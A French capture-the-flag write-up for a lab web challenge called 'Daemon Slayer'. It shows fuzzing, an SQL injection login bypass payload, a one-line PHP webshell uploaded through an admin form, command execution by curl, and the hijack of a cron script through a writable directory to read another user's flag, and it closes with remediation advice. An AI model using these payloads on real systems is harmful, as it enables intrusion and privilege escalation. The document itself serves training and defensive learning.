# Daemon Slayer

- **Catégorie :** Web
- **Difficulté :** medium
- **Cible :** `10.10.0.10:445` (Upper)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Fuzzing de l'application web
  └─> Découverte de la page admin cachée (/upper/admin/?page=demons)
        └─> Injection SQL sur le formulaire de connexion admin  →  bypass auth, accès admin
              └─> Upload d'un fichier PHP malveillant via la fonctionnalité "Demons List"
                    └─> Exécution de commandes (webshell) en tant que www-data
                          └─> Énumération système (users, /var/www, scripts, cron)
                                └─> Découverte du cron "immortality_check.sh" exécuté par muzan
                                      └─> Le dossier /var/www/scripts appartient à www-data → rm + recréation du script possible
                                            └─> Remplacement du script cron  →  exécution de commande en tant que muzan
                                                  └─> Lecture de /home/muzan/user.txt via le cron
                                                        └─> Flag  🏁
```

---

## Techniques utilisées

- Fuzzing de répertoires/fichiers pour découvrir une page d'administration cachée
- Injection SQL (bypass d'authentification sur le panel admin)
- Upload de fichier malveillant (webshell PHP) via une fonctionnalité légitime de l'application
- Exécution de commandes distantes (RCE) via webshell
- Énumération système (utilisateurs, arborescence web, permissions, crontab)
- Élévation de privilèges / pivot latéral via cron mal configuré (dossier writable par un utilisateur différent du propriétaire du fichier exécuté)

## Outils utilisés

`curl`, `bash` (base64), webshell PHP custom, `find`, `ls`, `cat`, `chmod`, `crontab`

---

## 1. Reconnaissance — fuzzing de l'application web

```bash
# Fuzzing des pages / paramètres de l'application
ffuf -u http://10.10.0.10:445/upper/FUZZ -w <wordlist>
```

```
admin/                  [Status: 200]
```

**Analyse :** le fuzzing a permis de mettre au jour une page d'administration non référencée dans la navigation publique, accessible à l'adresse :

```
http://10.10.0.10:445/upper/admin/?page=demons
```

Le paramètre `page=demons` laisse deviner une structure applicative basée sur l'inclusion de sous-pages (potentiellement vulnérable à d'autres classes de failles, non explorées ici puisque l'injection SQL a suffi).

---

## 2. Injection SQL sur le formulaire d'authentification admin

Le formulaire de connexion du panel admin (`/upper/admin/?page=demons`) ne filtrait/échappait pas correctement les entrées utilisateur envoyées à la requête SQL d'authentification.

```bash
# Payload d'injection SQL classique sur le champ login/mot de passe
' OR 1=1-- -
```

**Technique :** injection SQL de type authentication bypass. En injectant une condition toujours vraie (`OR 1=1`) et en commentant la suite de la requête (`-- -`), la requête `SELECT * FROM users WHERE login='...' AND password='...'` retourne un résultat valide sans connaître le mot de passe réel, ce qui permet de se connecter en tant qu'administrateur.

**Accès obtenu :** authentification réussie sur le panel `admin`, avec accès aux fonctionnalités de gestion (dont la fonctionnalité "Demons List").

---

## 3. Upload d'un webshell via la fonctionnalité "Demons List"

Une fois authentifié en admin, la section "Demons List" du panel permettait d'ajouter des entrées avec upload de fichier — sans validation stricte de l'extension/du type MIME côté serveur.

```bash
# Fichier envoyé via le formulaire d'upload de la Demons List
<?php echo shell_exec($_GET['cmd']); ?>
```

**Explication :** le fichier a été uploadé avec une extension `.php`, exécutable directement par le serveur web une fois déposé dans le dossier d'upload. Le fichier récupéré (`5.php`) a atterri dans :

```
/var/www/upper/upper/uploads/demons/5.php
```

Ce script PHP exécute la commande système passée dans le paramètre GET `cmd`, offrant une exécution de commandes arbitraire (RCE) sur le serveur.

**Accès obtenu :** exécution de commandes en tant que `www-data` via :
```
http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=<commande>
```

---

## 4. Énumération système post-exploitation

```bash
curl "http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=id"
curl "http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=ls%20-la%20/home"
curl "http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=ls%20-la%20/var/www"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)

drwx------ 1 muzan muzan 4096 Aug 27 09:34 muzan

drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 lower
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 scripts
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 upper
```

**Analyse :** le shell obtenu tourne en `www-data`, sans accès direct au home de l'utilisateur cible `muzan` (`drwx------`). L'exploration de `/var/www` révèle un dossier `scripts` contenant un script appartenant à `muzan`, potentiel vecteur de pivot.

---

## 5. Découverte du cron mal configuré

```bash
curl "http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=cat%20/etc/crontab"
curl "http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=ls%20-la%20/var/www/scripts"
curl "http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=ls%20-lad%20/var/www/scripts"
```

```
* * * * * muzan /var/www/scripts/immortality_check.sh

-rwxr-xr-x 1 muzan    muzan     535 Jul 23 13:42 immortality_check.sh

drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 /var/www/scripts
```

**Explication :** le script `immortality_check.sh` est exécuté chaque minute par le cron système, en tant qu'utilisateur `muzan`. Le fichier lui-même appartient à `muzan` (non modifiable directement en écriture par `www-data`), **mais le dossier parent `/var/www/scripts` appartient à `www-data`**. Sous Linux, la permission d'écriture sur un dossier permet de supprimer et recréer les fichiers qu'il contient, indépendamment des permissions du fichier lui-même. Un `rm` suivi d'une recréation du fichier suffit donc à en devenir propriétaire, et donc à en contrôler totalement le contenu — qui sera ensuite exécuté en tant que `muzan` à la prochaine exécution du cron.

---

## 6. Remplacement du script cron et exécution en tant que muzan

```bash
# Le fichier ne peut pas être écrasé directement (droits du fichier), on le supprime d'abord
curl -G "http://10.10.0.10:445/upper/uploads/demons/5.php" --data-urlencode "cmd=rm /var/www/scripts/immortality_check.sh"

# Script encodé en base64 pour éviter les problèmes de quoting multi-couches (shell -> curl -> PHP -> bash)
echo -e '#!/bin/bash\nfind /home/muzan -maxdepth 2 -type f > /tmp/loot.txt 2>&1' | base64 -w0

curl -G "http://10.10.0.10:445/upper/uploads/demons/5.php" --data-urlencode "cmd=echo IyEvYmluL2Jhc2gKZmluZCAvaG9tZS9tdXphbiAtbWF4ZGVwdGggMiAtdHlwZSBmID4gL3RtcC9sb290LnR4dCAyPiYxCg== | base64 -d > /var/www/scripts/immortality_check.sh"
curl -G "http://10.10.0.10:445/upper/uploads/demons/5.php" --data-urlencode "cmd=chmod +x /var/www/scripts/immortality_check.sh"
```

```
[fichier remplacé avec succès, propriétaire devenu www-data]
```

**Explication :** l'encodage base64 a été nécessaire car un premier essai d'écriture directe du script multi-lignes (avec guillemets imbriqués) a échoué à cause des couches de quoting successives entre le shell local, `curl`, le webshell PHP et bash côté serveur. Encoder la commande en une seule ligne sans caractères spéciaux, puis la décoder côté serveur, contourne ce problème.

---

## 7. Récupération du flag

Une fois le cron exécuté (délai maximum de 60 secondes) :

```bash
curl "http://10.10.0.10:445/upper/uploads/demons/5.php?cmd=cat%20/tmp/loot.txt"
```

```
/home/muzan/user.txt
```

Le chemin confirmé, lecture directe du flag :

```bash
cat /home/muzan/user.txt
```

```
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Panel admin découvrable par fuzzing** : ne pas se reposer sur l'obscurité (security through obscurity), et mettre en place une authentification forte + restriction d'accès par IP/VPN pour toute interface d'administration.
- **Injection SQL sur le formulaire d'authentification** : utiliser systématiquement des requêtes préparées (prepared statements / PDO avec paramètres liés) au lieu de concaténer les entrées utilisateur dans les requêtes SQL.
- **Upload de fichier sans validation** : whitelister strictement les extensions et types MIME autorisés, renommer les fichiers uploadés, les stocker hors de la webroot exécutable, et désactiver l'exécution de scripts dans le dossier d'upload (ex. via configuration serveur).
- **Cron exécuté par un utilisateur avec un dossier de script writable par un autre utilisateur** : s'assurer que les dossiers contenant des scripts exécutés par cron appartiennent au même utilisateur (ou à root) que le script lui-même, avec des permissions restrictives (`root:root`, `750` par exemple), pour empêcher tout remplacement par un utilisateur moins privilégié.
- **Principe du moindre privilège** : le compte `www-data` ne devrait avoir aucun droit d'écriture sur des ressources destinées à être exécutées par d'autres utilisateurs du système.